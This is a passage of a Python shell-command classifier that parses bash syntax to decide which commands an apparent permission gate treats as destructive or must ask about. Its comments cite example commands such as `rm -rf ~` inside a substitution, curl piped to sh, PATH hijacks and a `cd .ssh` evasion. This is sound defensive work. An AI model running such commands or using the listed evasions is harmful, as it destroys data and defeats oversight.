    tracker.step(" ", depth)
    if tracker.stray:
        return len(text) - 4, len(text) - 4
    return None


def _parse_case(text: str) -> tuple[list[str], list[str], str] | None:
    """Split ``case WORD in PATTERN) BODY ;; … esac`` into (subject and patterns, bodies, text after).

    None when it does not parse: the caller then fails toward asking."""
    size = len(text)

    def skip_blanks(index: int) -> int:
        while index < size and text[index] in " \t\n":
            index += 1
        return index

    def word_end(index: int) -> int:
        while index < size and text[index] not in " \t\n;&|<>()":
            step = _skip_word_part(text, index)
            index = step
        return index

    index = skip_blanks(4)
    subject_end = word_end(index)
    if subject_end == index:
        return None
    heads = [text[index:subject_end]]
    index = skip_blanks(subject_end)
    if text[index : index + 2] != "in" or text[index + 2 : index + 3] not in ("", " ", "\t", "\n", "("):
        return None
    index = skip_blanks(index + 2)
    bodies: list[str] = []
    while True:
        if text.startswith("esac", index) and text[index + 4 : index + 5] in ("", " ", "\t", "\n", ";", "&", "|", ")", ">", "<"):
            return heads, bodies, text[index + 4 :]
        if text[index : index + 1] == "(":
            index = skip_blanks(index + 1)
        pattern_end = _case_pattern_end(text, index)
        if pattern_end < 0:
            return None
        heads.append(text[index:pattern_end])
        clause = _case_clause_end(text, pattern_end + 1)
        if clause is None:
            return None
        body_end, index = clause
        bodies.append(text[pattern_end + 1 : body_end])
        index = skip_blanks(index)
        if index >= size:
            return None


FUNSUB_OPENERS = (" ", "\t", "\n", "|")
"""What follows the ``${`` of a bash 5.3 command substitution that needs no subshell (``${ cmd; }``,
``${| cmd; }``). Not the empty string: ``${`` at the end of the text opens nothing."""

GROUP_BRACE_BEFORE = ("", " ", "\t", "\n", ";", "&", "|", "(", ")")
GROUP_BRACE_AFTER = (" ", "\t", "\n", "")
"""What may stand either side of the ``{`` / ``}`` of a ``{ … }`` group: it is a word of its own, so a
blank, an operator or the start of the command before it (``{ ls; }``, ``{ ls;}``), a blank or the end after
the ``{``. ``{#``, ``{a,b}``, ``x{y`` and ``f}`` are words, not groups."""


COMMAND_POSITION_WORDS = frozenset({
    "if", "then", "elif", "else", "while", "until", "do", "!", "{", "time", "coproc",
})
TIME_VALUE_OPTIONS = frozenset({"-f", "-o", "--format", "--output"})
FUNCTION_HEAD_RE = re.compile(r"^(?:function\s+[^\s(){}]+(?:\s*\(\s*\))?|[^\s(){}]+\s*\(\s*\))$")
"""What may stand in front of a ``{`` that opens a group, in the text since the last separator: nothing,
grammar words that expect a command next (``then``, ``do``, ``!``, ``time [-p] [-f FMT]``,
``coproc [NAME]``, another ``{``) or the head of a function definition (``f()``, ``function f``)."""


def _command_position(prefix: str) -> bool:
    """Is ``prefix`` (the command text so far) only grammar that expects a command next?"""
    stripped = prefix.strip()
    if not stripped or FUNCTION_HEAD_RE.match(stripped):
        return True
    words = stripped.split()
    index = 0
    while index < len(words):
        word = words[index]
        index += 1
        if word == "time":
            while index < len(words) and words[index].startswith("-"):
                index += 2 if words[index] in TIME_VALUE_OPTIONS else 1
        elif word == "coproc":
            if index == len(words) - 1 and IDENTIFIER_RE.match(words[index]):
                index += 1  # `coproc NAME { … }`: NAME only when a compound command follows
        elif word not in COMMAND_POSITION_WORDS:
            # `{ f() {`, `then f() {`, `function f {`: the head of a definition is where a command may start (CR-03 it4)
            return bool(FUNCTION_HEAD_RE.match(" ".join(words[index - 1 :])))
    return True


PARAM_DEFAULT_OPERATORS = (":-", ":=", ":+", ":?", "-", "=", "+", "?")
PARAM_NAME_RE = re.compile(r"[!#]?(?:[A-Za-z_][A-Za-z0-9_]*|[0-9]+|[@*#?$!-])(?:\[[^\]]*\])?")


def _param_default_operator(text: str, open_index: int) -> bool:
    """Is the ``${`` whose ``{`` is at ``open_index`` a ``${name:-WORD}`` (or ``:=``, ``:+``, ``:?``, no colon)?

    In those WORDs a single quote inside a double-quoted expansion is an ordinary character (bash(1) QUOTING;
    bash 4.3+). For the pattern operators (``#``, ``%``, ``/``, ``^``, ``,``) the reading depends on the bash
    version, so the caller treats a quote there as unreadable (CR-01 it5)."""
    match = PARAM_NAME_RE.match(text, open_index + 1)
    if match is None:
        return False
    rest = text[match.end() : match.end() + 2]
    return any(rest.startswith(operator) for operator in PARAM_DEFAULT_OPERATORS)


def _matching_brace(text: str, open_index: int, in_double: bool = False) -> int:
    """Index of the ``}`` closing the ``{`` at ``open_index``; end of string if unbalanced.

    ``{`` opens ``${…}``; a blank or ``|`` after it makes it a bash 5.3 funsub ``${ cmd; }`` /
    ``${| cmd; }`` whose body is a command list with groups of its own. Quotes, escapes, ``$(…)`` and
    nested ``${…}`` are stepped over whole; the first unquoted ``}`` closes a plain expansion.

    ``in_double``: the expansion stands inside a double-quoted string, where a ``'`` in the WORD of
    ``${x:-WORD}`` is an ordinary character and opens no quote (CR-01 it5).
    """
    after = text[open_index + 1 : open_index + 2]
    funsub = bool(after) and after in " \t\n|"
    literal_single = in_double and not funsub and _param_default_operator(text, open_index)
    groups = 0
    index = open_index + 1
    quote: str | None = None
    while index < len(text):
        char = text[index]
        if quote:
            if char == "\\" and quote in ('"', "`"):
                index += 2
                continue
            if char == quote:
                quote = None
            index += 1
            continue
        if char == "\\":
            index += 2
            continue
        if char == "'" and literal_single:
            index += 1
            continue
        if char in "'\"`":
            quote = char
        elif char == "$" and text[index + 1 : index + 2] == "(":
            index = _matching(text, index + 1)
        elif char == "$" and text[index + 1 : index + 2] == "{":
            index = _matching_brace(text, index + 1, in_double)
        elif funsub and char == "{" and text[index - 1 : index] in GROUP_BRACE_BEFORE \
                and text[index + 1 : index + 2] in GROUP_BRACE_AFTER:
            groups += 1
        elif char == "}":
            if not funsub or not groups:
                return index
            groups -= 1
        index += 1
    return len(text)


def _function_body(text: str) -> str | None:
    """The body of a shell function definition, or None if this is not one.

    See :data:`FUNCTION_DEFINITION_RE`. The body has to be a real `{ … }` / `( … )` group, so a
    half-written definition falls back to ordinary classification rather than silently vanishing.
    """
    match = FUNCTION_DEFINITION_RE.match(text)
    if match is None:
        return None
    return _group_inner(match.group("body").strip())


def _group_inner(body: str) -> str | None:
    """Return the inside of a ``( … )`` or ``{ … }`` group, or None if this is not one."""
    if body.startswith("(") and body.endswith(")"):
        return body[1:-1]
    if body.startswith("{") and body.endswith("}") and body[1:2] in (" ", "\t", "\n"):
        return body[1:-1]
    return None


PREFIX_WORDS = frozenset({"if", "then", "elif", "else", "while", "until", "do", "!"})


def _compound_after_prefix(body: str) -> str | None:
    """The compound command (``{ … }``, ``( … )``, ``case … esac``) after leading grammar words, or None.

    ``then ( rm x )``, ``! { rm x; }``, ``time -p { rm x; }``, ``coproc NAME { rm x; }``: the words in
    front only say how the group is run, so the group is what gets classified (CR-05)."""
    rest = body
    while True:
        rest = rest.lstrip()
        word, end = _read_word(rest, 0)
        if word in PREFIX_WORDS:
            rest = rest[end:]
        elif word == "time":
            rest = rest[end:]
            while True:
                rest = rest.lstrip()
                option, end = _read_word(rest, 0)
                if not option.startswith("-"):
                    break
                rest = rest[end:]
                if option in TIME_VALUE_OPTIONS:
                    rest = rest.lstrip()
                    rest = rest[_read_word(rest, 0)[1] :]
        elif word == "coproc":
            rest = rest[end:].lstrip()
            name, end = _read_word(rest, 0)
            after = rest[end:].lstrip()
            if IDENTIFIER_RE.match(name) and after[:1] in ("{", "(") and not after.startswith("(("):
                rest = after  # `coproc NAME { … }`: NAME only when a compound command follows
        else:
            break
    if rest.startswith("(") or (rest.startswith("{") and rest[1:2] in (" ", "\t", "\n")):
        return rest
    if rest.startswith("case") and rest[4:5] in (" ", "\t", "\n"):
        return rest
    if rest is not body and FUNCTION_DEFINITION_RE.match(rest):
        return rest  # `then f() { … }`, `! function f { … }`: the definition is what gets classified (CR-03 it4)
    return None


def _classify_case(
    body: str, settings: GateSettings, cwd: _Cwd
) -> tuple[list[ShellSegment], list[str]]:
    """Classify ``case WORD in PATTERN) BODY ;; … esac``: every body is a command list (CR-05, WR-55).

    The subject and the patterns only matter for the substitutions in them. A ``case`` that does not
    parse gets the unparsed-shell placeholder: no mode runs text the classifier could not split."""
    parsed = _parse_case(body)
    if parsed is None:
        return _classify_text(UNPARSED_SHELL_SIGNATURE, settings, cwd)
    heads, bodies, after = parsed
    segments: list[ShellSegment] = []
    dropped: list[str] = []
    for head in heads:
        segments.extend(_lift_substitutions(head, settings, cwd)[1])
    for clause in bodies:
        clause_segments, clause_dropped = _classify_text(clause, settings, cwd)
        segments.extend(clause_segments)
        dropped.extend(clause_dropped)
    if after.strip():  # a redirection after `esac`
        tail_segments, tail_dropped = _classify_text(f": {after}", settings, cwd)
        segments.extend(tail_segments)
        dropped.extend(tail_dropped)
    return segments, dropped


_CLASSIFY_DEPTH: contextvars.ContextVar[int] = contextvars.ContextVar("lh_classify_depth", default=0)


def _classify_text(
    text: str, settings: GateSettings, cwd: _Cwd | None = None
) -> tuple[list[ShellSegment], list[str]]:
    """Steps 2-8 over a already-heredoc-stripped string; recursive for groups and payloads.

    ``cwd`` carries the directory a leading ``cd`` moved the shell to (finding R2a); a fresh one
    means "wherever the command started".

    The recursion is capped at :data:`MAX_GROUP_DEPTH` levels whatever the text looks like (WR-01 it5): the
    textual guard (:func:`_nesting_too_deep`) is a fast path that a misread quote can fool, this is not. A level
    past the cap is the unparsed-shell placeholder, which asks in every mode.
    """
    depth = _CLASSIFY_DEPTH.get()
    if depth >= MAX_GROUP_DEPTH:
        host, _, _, _ = _classify_one(UNPARSED_SHELL_SIGNATURE, settings, cwd)
        return ([host] if host is not None else []), []
    token = _CLASSIFY_DEPTH.set(depth + 1)
    try:
        return _classify_text_level(text, settings, cwd)
    finally:
        _CLASSIFY_DEPTH.reset(token)


def _classify_text_level(
    text: str, settings: GateSettings, cwd: _Cwd | None = None
) -> tuple[list[ShellSegment], list[str]]:
    segments: list[ShellSegment] = []
    dropped: list[str] = []
    previous_head: str | None = None
    cwd = _Cwd() if cwd is None else cwd
    for raw in _split_top_level(text):
        body = raw.text.strip()
        if not body:
            previous_head = None
            continue
        compound = _compound_after_prefix(body)
        if compound is not None:
            body = compound  # `time { … }`, `then ( … )`, `! case …`: the prefix runs nothing itself
        if body.startswith("case") and body[4:5] in (" ", "\t", "\n"):
            case_segments, case_dropped = _classify_case(body, settings, cwd)
            segments.extend(case_segments)
            dropped.extend(case_dropped)
            previous_head = None
            continue
        inner = _group_inner(body)
        subshell = inner is not None and body.startswith("(")
        function_name = ""
        if inner is None:
            inner = _function_body(body)
            subshell = True  # a definition's `cd` runs when the function is CALLED, not here
            if inner is None and FUNCTION_HEAD_WITH_BODY_RE.match(body):
                # CR-54 (it5): a definition whose body is not a bare `{ … }` / `( … )` (`f(){ …; } >/dev/null`,
                # `f() case … esac`): bash runs the body when f is called, and the classifier cannot say what it is.
                unparsed, _, _, _ = _classify_one(UNPARSED_SHELL_SIGNATURE, settings, cwd)
                if unparsed is not None:
                    segments.append(unparsed)
                previous_head = None
                continue
            if inner is not None:
                match = FUNCTION_DEFINITION_RE.match(body)
                function_name = (match.group("keyword_name") or match.group("name")) if match else ""
        if inner is not None:
            body_cwd = cwd.copy() if subshell else cwd
            group_segments, group_dropped = _classify_text(inner, settings, body_cwd)
            if function_name and (body_cwd.path, body_cwd.unresolvable) != (cwd.path, cwd.unresolvable):
                # calling it moves this shell (CR-54 it4); a body that ends in a relative directory is unknown
                ends = body_cwd.path if body_cwd.path and ABSOLUTE_PATH_RE.match(body_cwd.path) else None
                if ends and cwd.path and ends.startswith(cwd.path.rstrip("/") + "/"):
                    ends = None  # reached by a relative `cd` from where the definition is: it depends on the caller
                cwd.cd_functions[function_name] = None if body_cwd.unresolvable else ends
            if function_name and _text_changes_directory(inner):
                # CR-55 (it5): bash binds a function name when it is CALLED, so a body that changes directory (also one
                # reached through another function, a nested definition or `command_not_found_handle`) can move this
                # shell wherever the text calls it. From the definition on, the directory is not known.
                cwd.unresolvable = True
            segments.extend(group_segments)
            dropped.extend(group_dropped)
            previous_head = None
            continue
        residual, lifted = _lift_substitutions(body, settings, cwd)
        segments.extend(lifted)
        host, extras, host_dropped, head = _classify_one(residual, settings, cwd)
        dropped.extend(host_dropped)
        if host is not None:
            if (
                raw.piped
                and previous_head in settings.pipe_to_shell_sources
                and head in settings.pipe_to_shell_sinks
                and not host.inline_interpreter
            ):
                # `pipe_to_shell` rather than the signature is what `auto` reads: the sink's
                # signature is a bare `sh` or `python3`, which means nothing on its own — the
                # danger is that the code arriving on the pipe has not been read by anyone.
                #
                # `not host.inline_interpreter` is what separates the two shapes that look
                # identical in a pipeline. `curl … | python3` and `curl … | sh` read their
                # PROGRAM from stdin: the download is the code, and nobody has seen it. `curl …
                # | python3 -c '<program>'` does not — the program is the `-c` argument, right
                # there on the command line, and the download is its DATA. Without this test the
                # rule fired on `curl -s localhost:8000/v1/models | python3 -c 'json.load(…)'`,
                # which was 9 of the 29 prompts a replay of the owner's 384-session corpus
                # raised in `auto`: a third of the whole ask budget spent on a command whose code
                # the person could read in the prompt itself. The sink still classifies as
                # `interpreter-inline`, which is where an inline program belongs.
                host = replace(host, destructive=True, read_only=False, pipe_to_shell=True)
            segments.append(host)
        segments.extend(extras)
        previous_head = head
    return segments, dropped


# --------------------------------------------------------------------------- step 2

def _lift_substitutions(
    text: str, settings: GateSettings, cwd: _Cwd | None = None
) -> tuple[str, list[ShellSegment]]:
    """PRD §3.2 step 2: lift ``$(…)``, backticks, ``<(…)`` and ``>(…)`` into their own segments.

    Recursive, and done *before* the drop rule of step 6, so ``export X=$(rm -rf ~)`` is
    classified by its inner command even though the ``export`` shell is dropped
    (critic finding 3). Single quotes suspend substitution; double quotes do not.
    """
    out: list[str] = []
    lifted: list[ShellSegment] = []
    index = 0
    in_double = False

    def recurse(inner: str) -> None:
        # A substitution runs in a subshell: it inherits the directory and cannot change ours.
        inner_segments, _ = _classify_text(inner, settings, (cwd or _Cwd()).copy())
        lifted.extend(inner_segments)

    while index < len(text):
        char = text[index]
        if char == "\\" and index + 1 < len(text):
            out.append(text[index : index + 2])
            index += 2
            continue
        if char == "'" and not in_double:
            end = text.find("'", index + 1)
            end = len(text) - 1 if end == -1 else end
            out.append(text[index : end + 1])
            index = end + 1
            continue
        if char == '"':
            in_double = not in_double
            out.append(char)
            index += 1
            continue
        if text[index : index + 3] == "$((" and _is_arithmetic(text, index + 1):
            # Arithmetic runs whatever `$(…)` and backticks it holds (`$(( $(rm x) + 1 ))`); nothing else.
            end = _matching(text, index + 1)
            _, inner_lifted = _lift_substitutions(text[index + 3 : end - 1], settings, cwd)
            lifted.extend(inner_lifted)
            out.append(SUBSTITUTION_SENTINEL)
            index = end + 1
            continue
        if char == "$" and text[index + 1 : index + 2] == "(":
            end = _matching(text, index + 1)
            recurse(text[index + 2 : end])
            out.append(SUBSTITUTION_SENTINEL)
            index = end + 1
            continue
        if char == "$" and text[index + 1 : index + 2] == "{" and text[index + 2 : index + 3] in FUNSUB_OPENERS:
            # CR-56: bash 5.3 `${ cmd; }` and `${| cmd; }` run their body in THIS shell, like `$(…)`.
            end = _matching_brace(text, index + 1)
            recurse(text[index + 2 + (text[index + 2] == "|") : end])
            out.append(SUBSTITUTION_SENTINEL)
            index = end + 1
            continue
        if char == "`":
            end = _closing_backtick(text, index)
            recurse(BACKTICK_ESCAPED_RE.sub(r"\1", text[index + 1 : end]))
            out.append(SUBSTITUTION_SENTINEL)
            index = end + 1
            continue
        if char in "<>" and not in_double and text[index + 1 : index + 2] == "(":
            end = _matching(text, index + 1)
            recurse(text[index + 2 : end])
            out.append(SUBSTITUTION_SENTINEL)
            index = end + 1
            continue
        out.append(char)
        index += 1
    return "".join(out), lifted


BACKTICK_ESCAPED_RE = re.compile(r"\\([$`\\])")
"""Inside backticks a backslash is literal except before ``$``, `` ` `` and ``\\``, where the shell drops it
before it runs the body (bash(1) "Command Substitution"): `` `echo \\`rm x\\`` `` runs ``echo `rm x` ``."""


def _closing_backtick(text: str, open_index: int) -> int:
    """Index of the backtick closing the one at ``open_index``, skipping backslash pairs; end if none (CR-55)."""
    index = open_index + 1
    while index < len(text):
        if text[index] == "\\":
            index += 2
        elif text[index] == "`":
            return index
        else:
            index += 1
    return len(text)


def _matching(text: str, open_index: int) -> int:
    """Index of the ``)`` closing the ``(`` at ``open_index``; end of string if unbalanced.

    The ``)`` that ends a ``case`` pattern inside it closes nothing (:class:`_CaseTracker`)."""
    depth = 0
    index = open_index
    quote: str | None = None
    tracker = _CaseTracker()
    while index < len(text):
        char = text[index]
        if quote:
            if char == "\\" and quote == '"' and index + 1 < len(text):
                index += 2
                continue
            if quote == '"' and (end := _quoted_substitution_end(text, index)) is not None:
                index = end  # a substitution inside the string has quotes of its own (CR-07 it4)
                continue
            if char == quote:
                quote = None
            index += 1
            continue
        if char == "\\":
            tracker.opaque()
            index += 2
            continue
        if char in "'\"":
            quote = char
            tracker.opaque()
            index += 1
            continue
        if char == "`":
            tracker.opaque()
            index = _closing_backtick(text, index) + 1
            continue
        if char == "$" and text[index + 1 : index + 2] == "{":
            tracker.opaque()
            index = _matching_brace(text, index + 1) + 1
            continue
        tracker.step(char, depth)
        if char == "(":
            depth += 1
        elif char == ")":
            if tracker.at_pattern_end(depth):
                tracker.pattern_end()
            else:
                depth -= 1
                if depth == 0:
                    return index
        index += 1
    return len(text)


# --------------------------------------------------------------------------- steps 4-8

def _classify_one(
    text: str, settings: GateSettings, cwd: _Cwd | None = None
) -> tuple[ShellSegment | None, list[ShellSegment], list[str], str | None]:
    """The classification of one command, its host segment carrying the files its ``<`` redirects read."""
    host, extras, dropped, head = _classify_command(text, settings, cwd)
    reads = tuple(_extract_redirections(text)[2])
    return (replace(host, read_targets=reads) if host and reads else host), extras, dropped, head


def _classify_command(
    text: str, settings: GateSettings, cwd: _Cwd | None = None
) -> tuple[ShellSegment | None, list[ShellSegment], list[str], str | None]:
    """One command: redirections, drop rule, wrapper peel, payload lift, signature, targets.

    Returns ``(host segment or None if dropped, lifted payload segments, dropped texts,
    head token)``. PRD §3.2 steps 4-8. A ``cd`` here moves ``cwd`` for the segments after it.
    """
    cwd = _Cwd() if cwd is None else cwd
    command_text, redirect_targets, _ = _extract_redirections(text)
    argv, prefix_assignments = _strip_prefixes(_tokenize(command_text))
    program = argv[0] if argv else ""  # as written: the verdict's tool-script rule reads the path
    if argv:
        argv = [_basename(argv[0]), *argv[1:]]
    # An assignment that redirects what runs is recognised BEFORE the drop paths below discard it:
    # `PATH=./d;` and `export PATH=./d` are dropped segments, yet every later segment of this shell
    # runs under them (D-28). The flag is only ever set here, never cleared.
    if _sequence_env_redirect(argv, prefix_assignments, settings):
        cwd.env_redirect = True
    assigned_cdpath = _assigned_cdpath(argv, prefix_assignments)
    if assigned_cdpath is not None:
        cwd.cdpath = assigned_cdpath
    if argv:
        cwd.call(argv[0])  # a function or alias whose body changes the directory is being called
    if argv and argv[0] == "alias":
        for token in argv[1:]:
            name, equals, value = token.partition("=")
            if equals and _body_changes_directory(_tokenize(value)):
                cwd.cd_functions[name] = None
    if not argv:
        if not redirect_targets:
            return None, [], [text.strip()] if text.strip() else [], None
        return (
            _make_segment(REDIRECT_ONLY_SIGNATURE, (), settings, redirect_targets, cwd=cwd),
            [], [], None,
        )

    # The directory moves whether or not the segment is dropped (finding R2a).
    if argv[0] in DIRECTORY_CHANGE_COMMANDS:
        _apply_cd(cwd, argv)
    elif argv[0] in DIRECTORY_RESTORE_COMMANDS:
        cwd.unresolvable = True

    # Step 6 — drop only the exact no-op segments; after step 2 no substitution survives here.
    if argv[0] in settings.dropped_commands and not redirect_targets:
        return None, [], [text.strip()], argv[0]

    peeled, peeled_assignments, directories = _peel(argv, settings)
    if not peeled:
        return None, [], [text.strip()], None
    peeled_cdpath = _assigned_cdpath([], peeled_assignments)
    if peeled_cdpath is not None:
        cwd.cdpath = peeled_cdpath  # `env CDPATH=~ zsh -c 'cd .ssh'` is `CDPATH=~ zsh -c …` (CR-56 it5)
    if peeled[0] != argv[0]:
        cwd.call(peeled[0])
    if len(peeled) < len(argv) and peeled[0] in DIRECTORY_CHANGE_COMMANDS | DIRECTORY_RESTORE_COMMANDS:
        # `builtin cd`, `command cd`, `time cd` run in THIS shell; any other wrapper's `cd` is an external
        # program that moves nothing, but the directory is made unknown rather than guessed (CR-54 it4).
        if argv[0] in SHELL_RUNS_PEELED_BUILTIN and peeled[0] in DIRECTORY_CHANGE_COMMANDS:
            _apply_cd(cwd, peeled)
        else:
            cwd.unresolvable = True
    if peeled is not argv and _sequence_env_redirect(peeled, [], settings):
        cwd.env_redirect = True  # `builtin export PATH=./d`, `command export …`
    if len(peeled) < len(argv):
        program = peeled[0]  # only the wrapper's word was shortened; the peeled one is as written
    # `NAME=v cmd` and `env NAME=v cmd` hit one rule (D-27); it applies to this command and to
    # every payload lifted from it (D-57), never to the commands after it.
    env_redirect = _assignments_redirect([*prefix_assignments, *peeled_assignments], settings)
    if directories:
        # `env -C DIR cmd` runs `cmd` in DIR and leaves this shell where it is (WR-02).
        cwd = cwd.copy()
        for directory in directories:
            if directory.startswith("-"):
                cwd.unresolvable = True
            else:
                _apply_cd(cwd, ["cd", directory])
    return _build(
        peeled, settings, redirect_targets, cwd, program=program, env_redirect=env_redirect
    )


def _strip_prefixes(argv: list[str]) -> tuple[list[str], list[str]]:
    """Drop the leading tokens that are not the command: keywords and ``K=V`` assignments.

    ``A=1 rm -rf x`` is a plain shell assignment prefix — the same evasion ``env A=1 rm -rf x``
    uses, without the ``env`` (PRD §3.2 step 4). See :data:`SHELL_KEYWORDS`.

    Returns the remaining argv and the ``K=V`` tokens it skipped (keywords are skipped but not
    reported), so the caller can ask whether an assignment redirects what runs (D-25).
    """
    index = 0
    assignments: list[str] = []
    while index < len(argv):
        token = argv[index]
        if token in SHELL_KEYWORDS:
            index += 1
        elif ASSIGNMENT_RE.match(token):
            assignments.append(token)
            index += 1
        else:
            break
    return argv[index:], assignments


def _is_redirect_env_name(name: str, settings: GateSettings) -> bool:
    """True when ``name`` is on the settings' env-redirect table and not excluded (D-25, D-26).

    Case-sensitive, unlike :func:`_is_dangerous_git_key`: environment names are."""
    return name not in ENV_REDIRECT_EXCLUDED and any(
        fnmatch.fnmatchcase(name, pattern) for pattern in settings.exec_redirect_env_vars
    )


def _value_keeps_tier(value: str, settings: GateSettings) -> bool:
    """True when a command-valued variable's VALUE is itself a read-only command line (D-38).

    The value goes through the full classifier with :data:`OPERAND_PLACEHOLDER` appended, because
    git appends its operands; it keeps the tier only when there is at least one segment and every
    segment is read-only with no write targets, no env redirect and no inline danger. Recursion is
    bounded by the value's own length: each level classifies a strictly shorter string.

    A program spelled as a path (``./cat``, ``bin/cat``) never keeps it (WR-55 / IN-01): the classifier
    signs by basename, so ``GIT_EXTERNAL_DIFF=./cat git diff`` would read as ``cat`` while running a
    file the workspace controls. The value must name a command, resolved from PATH."""
    classified = classify_shell(f"{value} {OPERAND_PLACEHOLDER}", settings)
    return bool(classified.segments) and all(
        not any(separator in segment.program for separator in PATH_SEPARATORS)
        and segment.read_only
        and not segment.write_targets
        and not segment.env_redirect
        and not segment.inline_interpreter
        for segment in classified.segments
    )


def _assignment_redirects(token: str, settings: GateSettings) -> bool:
    """Does the ``NAME=value`` assignment ``token`` redirect what runs (D-27)?

    A table name sets it on any value, empty included; the six command-valued names are exempt
    when the value is empty or reads as a read-only command line."""
    name, _, value = token.partition("=")
    name = name.removesuffix("+")  # `PATH+=./d` appends to PATH: it redirects what runs the same way
    if not _is_redirect_env_name(name, settings):
        return False
    if name in COMMAND_VALUED_ENV_VARS:
        return bool(value) and not _value_keeps_tier(value, settings)
    return True


def _assignments_redirect(tokens: Sequence[str], settings: GateSettings) -> bool:
    """True when any of the ``NAME=value`` tokens redirects what runs."""
    return any(_assignment_redirects(token, settings) for token in tokens)


def _variable_name(token: str) -> str | None:
    """The variable name a ``printf -v`` / ``read`` operand names, array subscript dropped."""
    name = token.split("[", 1)[0]
    return name if IDENTIFIER_RE.match(name) else None


def _printf_variable(argv: Sequence[str]) -> str | None:
    """The NAME of ``printf -v NAME`` / ``printf -vNAME``, read off the leading options."""
    index = 1
    while index < len(argv) and argv[index].startswith("-") and argv[index] != "--":
        token = argv[index]
        if token == PRINTF_VARIABLE_FLAG:
            return _variable_name(argv[index + 1]) if index + 1 < len(argv) else None
        if token.startswith(PRINTF_VARIABLE_FLAG):
            return _variable_name(token[len(PRINTF_VARIABLE_FLAG):])
        index += 1
    return None


def _read_variables(argv: Sequence[str]) -> list[str]:
    """Every variable name ``read`` assigns: its identifier operands and the ``-a`` array."""
    names: list[str] = []
    index = 1
    options_done = False
    while index < len(argv):
        token = argv[index]
        index += 1
        if not options_done and token == "--":
            options_done = True
            continue
        if not options_done and token.startswith("-") and token != "-":
            for position, letter in enumerate(token[1:], start=1):
                flag = f"-{letter}"
                if flag != READ_ARRAY_FLAG and flag not in READ_VALUE_FLAGS:
                    continue
                attached = token[position + 1:]
                if attached:
                    value = attached
                elif index < len(argv):
                    value = argv[index]
                    index += 1
                else:
                    value = ""
                if flag == READ_ARRAY_FLAG:
                    name = _variable_name(value)
                    if name:
                        names.append(name)
                break
            continue
        name = _variable_name(token)
        if name:
            names.append(name)
    return names


def _hash_pins_a_path(argv: Sequence[str]) -> bool:
    """``hash -p`` in any option spelling (``-p``, ``-rp``), read off the leading options."""
    for token in argv[1:]:
        if not token.startswith("-") or token == "-" or token == "--":
            return False
        if not token.startswith("--") and HASH_PATH_FLAG[1] in token[1:]:
            return True
    return False


def _has_computed_name(token: str) -> bool:
    """Is this ``NAME=value`` operand's NAME built at run time (``$V``, ``${V}``, ``$(…)``, a backtick)?"""
    name, equals, _ = token.partition("=")
    return bool(equals) and not token.startswith("-") and ("$" in name or "`" in name)


def _sequence_env_redirect(
    argv: Sequence[str], assignments: Sequence[str], settings: GateSettings
) -> bool:
    """Does this command set, for the REST of the shell sequence, a variable that redirects what
    runs (D-28, D-57)?

    ``argv`` is the command after its prefixes; ``assignments`` are the ``K=V`` prefixes the
    command carried. A bare assignment (empty ``argv``) sets them; ``export``/``declare``/
    ``typeset``/``readonly``/``local`` set their ``NAME=value`` operands; ``printf -v`` and
    ``read`` set a variable whose value is unknown, so every table name counts but the excluded
    one; ``hash -p`` pins a program path. Anything else returns False: an inline ``PATH=./d ls``
    applies to that command only and is the inline rule's.
    """
    if not argv:
        return _assignments_redirect(assignments, settings)
    head = argv[0]
    if head in ENV_CARRIER_DECLARERS:
        # WR-56: `export $V=./d` / `export P${x}ATH=./d` set a variable whose NAME is computed. It may be
        # PATH, and the classifier cannot tell, so it counts as redirecting (the way an unknown value does).
        if any(_has_computed_name(t) for t in argv[1:]):
            return True
        return _assignments_redirect([t for t in argv[1:] if ASSIGNMENT_RE.match(t)], settings)
    if head == "printf":
        name = _printf_variable(argv)
        return name is not None and _is_redirect_env_name(name, settings)
    if head == "read":
        return any(_is_redirect_env_name(name, settings) for name in _read_variables(argv))
    if head == "hash":
        return _hash_pins_a_path(argv)
    return False


def _basename(token: str) -> str:
    """Command name without its directory (see :data:`PATH_SEPARATORS`)."""
    for separator in PATH_SEPARATORS:
        token = token.rsplit(separator, 1)[-1]
    return token


def _build(
    argv: list[str], settings: GateSettings, redirect_targets: list[str], cwd: _Cwd | None = None,
    *, program: str = "", env_redirect: bool = False,
) -> tuple[ShellSegment | None, list[ShellSegment], list[str], str | None]:
    """Signature + payload lifting for a peeled argv (PRD §3.2 steps 5, 7, 8). ``program`` is the
    word ``argv[0]`` was shortened from (:attr:`ShellSegment.program`); a caller whose ``argv[0]`` is
    still as written leaves it empty. ``env_redirect`` is the inline-assignment fact for this
    command (D-27): it is passed to every payload lifted from it (D-57)."""
    program = program or argv[0]
    argv = [_basename(argv[0]), *argv[1:]]
    head = argv[0]
    # `git --git-dir=X` repoints the repository exactly as `GIT_DIR=X` does (D-49).
    # WR-02 (it4): only among git's GLOBAL options, before the subcommand: `git rev-parse --git-dir` prints.
    # CR-51 (it4): so does an inline `-c KEY=…` the display allow-list does not know, and `--exec-path=DIR`.
    env_redirect = env_redirect or (
        (head == "git" and _git_redirects_what_runs(argv)) or (head == "docker" and _docker_redirects_daemon(argv))
    )
    extras: list[ShellSegment] = []
    cwd = _Cwd() if cwd is None else cwd

    runner = _composing_runner(argv, settings)
    if runner is not None:
        prefix, inner_argv = runner
        host, inner_extras, _, _ = _build(
            inner_argv, settings, redirect_targets, cwd, env_redirect=env_redirect
        )
        if host is None:  # pragma: no cover - inner argv is non-empty by construction
            host = _make_segment(prefix, tuple(argv), settings, redirect_targets, cwd=cwd,
                                 program=program, env_redirect=env_redirect)
        else:
            host = replace(
                host,
                signature=f"{prefix} {host.signature}",
                argv=tuple(argv),
                read_only=False,
                program=program,
            )
        return host, inner_extras, [], head

    if head in PURE_EXEC_WRAPPERS:
        extras.extend(_wrapped_command_segments(argv, settings, cwd, env_redirect))

    payload_argvs: list[list[str]] = []
    payload_texts: list[str] = []
    find_delete = False
    if head in settings.payload_commands:
        if head == FIND_COMMAND:
            payload_argvs, find_delete = _find_payloads(argv)
        else:
            payload = _command_payload(argv)
            if payload:
                payload_argvs.append(payload)

    signature, inline = _signature(argv, settings, find_delete=find_delete)
    inline = inline or _runs_named_program(argv)
    force_destructive = False
    force_read_only = False
    if signature == GIT_CONFIG_SIGNATURE:
        signature, force_destructive, force_read_only = _git_config_facts(argv, settings)
    if signature == GIT_PUSH_SIGNATURE and _pushes_a_ref_deletion(argv):
        signature = GIT_PUSH_DELETE_SIGNATURE
    elif signature == GIT_PUSH_SIGNATURE and _pushes_a_forced_ref(argv):
        signature = GIT_PUSH_FORCE_SIGNATURE
    if head == "git":
        extras.extend(_git_inline_config_segments(argv, settings))

    if _is_shell_interpreter(head, settings):
        payload_texts = _inline_payloads(argv, settings)
